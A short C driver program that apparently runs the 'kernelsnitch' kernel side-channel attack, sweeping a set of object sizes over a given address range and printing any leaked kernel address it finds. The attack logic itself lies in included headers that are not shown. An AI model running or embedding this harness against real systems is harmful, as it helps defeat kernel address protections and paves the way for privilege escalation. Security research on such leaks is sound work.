#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include <time.h>
#include <sched.h>
#include <pthread.h>
#include <sys/syscall.h>
#include "kernelsnitch/utils.h"
#include "kernelsnitch/kernelsnitch.h"
unsigned long long ks_scan_lo = 0;
unsigned long long ks_scan_hi = 0;
int main(int argc, char **argv) {
  if (argc < 3) { printf("usage: %s LO HI\n", argv[0]); return 1; }
  ks_scan_lo = strtoull(argv[1], 0, 0);
  ks_scan_hi = strtoull(argv[2], 0, 0);
  size_t szs[] = {0x300,0x340,0x360,0x380,0x3a0,0x3c0,0x3e0,0x400,0x440,0x480};
  for (unsigned i = 0; i < sizeof(szs)/sizeof(szs[0]); i++) {
    size_t r = kernelsnitch(szs[i], 3);
    printf("SWEEP sz=%#zx order=3 => mm=%#zx %s\n", szs[i], r, r==(size_t)-1?"MISS":"HIT");
    fflush(stdout);
    if (r != (size_t)-1) break;
  }
  return 0;
}
